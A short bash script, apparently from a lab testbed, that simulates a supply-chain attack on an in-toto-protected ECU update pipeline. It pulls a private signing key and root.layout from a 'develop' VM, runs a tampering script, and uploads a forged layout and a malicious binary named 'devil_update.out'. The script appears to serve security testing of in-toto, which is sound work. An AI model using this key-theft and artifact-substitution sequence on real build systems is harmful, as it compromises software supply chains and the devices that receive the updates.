#!/bin/bash
# 実行権限：chmod +x attack_intoto_surreptitious_changes.sh
set -e

DEVELOP_LAYOUT=/home/vagrant/scudo/suppliers_repo/layout_file
ATTACKER=/home/vagrant/scudo/attacker
LAYOUT_KEY=/home/vagrant/scudo/in_toto/demo/owner_ecu01

# 鍵の種類で処理を分ける
if [ "$1" = "--key-layout" ]; then
    # develop VMから正規のroot.layoutと鍵を取得
    echo ">>    develop VMからroot.layoutと鍵を取得"
    curl http://develop:8000/download/suppliers_repo/layout_file/root.layout \
         -o ecu01/root.layout
    curl http://develop:8000/download/in_toto/demo/owner_ecu01/ecu01 \
         -o ecu01/key/ecu01

    echo ">>    取得したroot.layoutを改ざん(鍵あり)"    
    python3 ecu01/key_compromise_layout.py

    # develop VMに改ざん済みroot.layoutとartifactsを格納
    echo ">>    developに改ざんしたroot.layoutと悪意あるバイナリを格納"
    curl -F "file=@${ATTACKER}/ecu01/root.layout" \
         -F "path=suppliers_repo/layout_file/"  http://develop:8000/upload
    curl -F "file=@${ATTACKER}/ecu01/devil_update.out" \
         -F "path=suppliers_repo/"  http://develop:8000/upload

elif [ "$1" = "--key-link" ]; then
    # develop VMから正規のroot.layoutと鍵を取得
    echo ">>    develop VMからroot.layoutと鍵を取得"
    curl http://develop:8000/download/suppliers_repo/layout_file/root.layout \
         -o ecu01/root.layout
    curl http://develop:8000/download/in_toto/demo/owner_ecu01/ecu01 \
         -o ecu01/key/ecu01

    echo ">>    取得したroot.layoutを改ざん(鍵あり)"
    python3 ecu01/surreptitious_changes_layout.py comp_key
else
    echo ">>    存在しない引数です：$1"
    exit 1
fi